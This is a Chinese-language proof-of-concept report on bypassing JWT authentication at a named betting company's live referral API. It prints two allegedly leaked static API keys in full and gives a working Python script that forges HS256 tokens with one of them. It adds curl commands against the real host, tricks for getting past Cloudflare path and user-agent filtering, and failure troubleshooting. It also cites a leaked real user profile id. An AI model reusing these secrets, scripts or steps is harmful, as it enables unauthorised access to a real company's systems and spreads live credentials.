# Betika referral /referral-code —— 泄露 apiKey 作 HS256 验签密钥，自签 JWT 穿透认证层

## 0. 结论一句话
`GET https://referral-ke.betika.com/referral-code` 的 Bearer JWT 验签密钥 = betika-shop 源码泄露的静态 apiKey
`5eBOGiKXt7dsKwaaJcRX8owIH7BbJ8F9`。用它在本地 HS256 自签任意 claims 即可通过验签层（响应从 401 变 400
`Invalid profile id`），同 claims 换任何别的密钥立刻回 401。认证层可被任意第三方伪造通过；业务层对 profile_id
统一拒绝，本次未取到推荐码/返利数据。

## 1. 前置条件
1. 已取得泄露 apiKey `5eBOGiKXt7dsKwaaJcRX8owIH7BbJ8F9`（betika-shop 前端源码/构建产物常量，本任务既有资产）。
   同仓另一把 `SRKaCKCi1c5Js1ufGwvDTLvPgR5V5mp8` 在本服务上**不被采信**，只作阴性对照。
2. 入口契约来自玩家端 SPA 分块：`{referralUrl}/referral-code`，带 `Authorization: Bearer <token>`。
3. 主机根路径被 Cloudflare 主机规则 403，但 `/referral-code` 被**精确路径**白名单放行 —— 路径不能加尾斜杠/query。
4. 必须带正常浏览器 UA；本机有系统代理时加 `--noproxy '*'` 复测一次，避免代理改写回包污染 md5 判据。
5. 零账号、零 Cookie，全程只读 GET。

## 2. 自签 JWT（本地，无服务端交互）
claims 与真实玩家会话同构，`iss` 为 `http://betika.com`，profile_id 同时出现在顶层和 user 对象里：

```python
#!/usr/bin/env python3
# betika_referral_code_jwt.py —— 纯 stdlib，HS256 自签
import argparse, base64, hashlib, hmac, json, time

B64 = lambda b: base64.urlsafe_b64encode(b).rstrip(b'=')

def mint(key: str, pid, msisdn="251700000000") -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {
        "iss": "http://betika.com",
        "profile_id": pid,                      # 必须是整数；字符串型会 401
        "user": {"profile_id": pid, "msisdn": msisdn},
        "iat": int(time.time()),
        "exp": int(time.time()) + 3600,
    }
    signing_input = B64(json.dumps(header, separators=(',', ':')).encode()) + b'.' + \
                    B64(json.dumps(payload, separators=(',', ':')).encode())
    sig = hmac.new(key.encode(), signing_input, hashlib.sha256).digest()
    return (signing_input + b'.' + B64(sig)).decode()

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True)
    ap.add_argument("--pid", default="1")
    ap.add_argument("--msisdn", default="251700000000")
    a = ap.parse_args()
    pid = int(a.pid) if a.pid.isdigit() else a.pid
    print(mint(a.key, pid, a.msisdn))
```

## 3. 三条对照（缺一不可）

### ① 匿名基线 —— 拿到 401 的响应形状与 md5
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
curl -s --noproxy '*' -o anon.body -w '%{http_code} %{size_download}\n' \
  -H "User-Agent: $UA" \
  'https://referral-ke.betika.com/referral-code'
cat anon.body; md5sum anon.body
```
期望：`401 50`，`{"error":"Unauthorized request","status_code":401}`，md5 `795082c17fda30a1`。

### ② 5eBOG 自签 —— 跨过验签层，进入业务层
```bash
TOKEN=$(python3 betika_referral_code_jwt.py --key 5eBOGiKXt7dsKwaaJcRX8owIH7BbJ8F9 --pid 1)
curl -s --noproxy '*' -o five.body -w '%{http_code} %{size_download}\n' \
  -H "User-Agent: $UA" -H "Authorization: Bearer $TOKEN" \
  'https://referral-ke.betika.com/referral-code'
cat five.body; md5sum five.body
```
期望：`400 48`，`{"error":"Invalid profile id","status_code":400}`，md5 `ded47ddc3e0dcd39`。
400 是业务层对 profile_id 的拒绝 —— 说明**签名已经过了**。

### ③ 阴性对照 —— 唯一变量是密钥
```bash
for K in 'SRKaCKCi1c5Js1ufGwvDTLvPgR5V5mp8' "$(openssl rand -hex 24)"; do
  T=$(python3 betika_referral_code_jwt.py --key "$K" --pid 1)
  curl -s --noproxy '*' -o rand.body -w "$K -> %{http_code} %{size_download} " \
    -H "User-Agent: $UA" -H "Authorization: Bearer $T" \
    'https://referral-ke.betika.com/referral-code'
  md5sum rand.body
done
```
期望：两把都 `401 50`，md5 与匿名基线**逐字节相同**。

## 4. 判据
| 条件 | 现象 | 含义 |
|---|---|---|
| 无 Authorization | 401 / 50B / md5 795082c1… | 认证层拦截 |
| 5eBOG 自签 | 400 / 48B / md5 ded47ddc… | 通过验签，业务层按 pid 查库拒绝 |
| SRKa / 随机密钥同 claims | 401 / 50B（=匿名） | 密钥不对即被拒，证明分叉只由密钥决定 |
| 5eBOG + profile_id 为字符串 | 401 | 服务端确实解析并校验 claims，非「无条件放行」 |

## 5. 受影响面（诚实标注）
- `referral-ke.betika.com/referral-code`：命中的主机。
- `ug-promotions-referral-api.betika.com/referral-code`：同一把 5eBOG JWT 仍 401，该主机不采信这把 key。
- `referral-ug.betika.com/referral-code`：502/1446B（源站后端死），无法判断。
- `accumulator-ke.betika.com/fetch-referrals`：5eBOG / SRKa / 随机三者同为 401/24B，另一套验签密钥。
- 影响上限：业务层对离线泄露的真实 pid 2845905 与 pid=1 返回**同一个 400 响应**（md5 相同），未出现按 pid 取值的字段分叉，本次未读到推荐码、返利余额或团队数据。定级 medium（认证层穿透，数据面未突破）。

## 6. 失败时的常见原因
1. 默认 curl UA → 吃 Cloudflare 质询/403；换浏览器 UA。
2. 路径写成 `/referral-code/` 或带 query → 不在 CF 精确白名单，403。
3. `profile_id` 给字符串而非整数 → 401，容易误判成「密钥不对」。
4. 用了 SRKa 或别的 key → 必然 401，别把它当成本服务密钥。
5. 系统代理改写回包 → md5 判据错乱；加 `--noproxy '*'` 直连复核。
6. 打错主机（ug-promotions / referral-ug）→ 同族不同部署，结论不一致。

## 7. 证伪条件
若同 claims 的**随机密钥**自签也返回 400 `Invalid profile id`，则「验签密钥被 5eBOG 穿透」不成立（实测为 401）。